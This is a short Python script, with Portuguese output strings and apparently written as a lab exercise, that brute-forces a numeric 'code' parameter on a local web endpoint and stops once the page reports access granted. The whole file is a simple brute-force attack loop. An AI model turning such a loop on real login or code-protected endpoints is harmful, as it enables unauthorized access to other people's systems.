import requests

url = "http://localhost:5000/secret"

for codigo in range(1, 21):
    params = {"code": codigo}
    r = requests.get(url, params=params)

    if "ACESSO CONCEDIDO" in r.text:
        print(f"[+] CÓDIGO ENCONTRADO: {codigo}")
        break
    else:
        print(f"Tentando {codigo}...")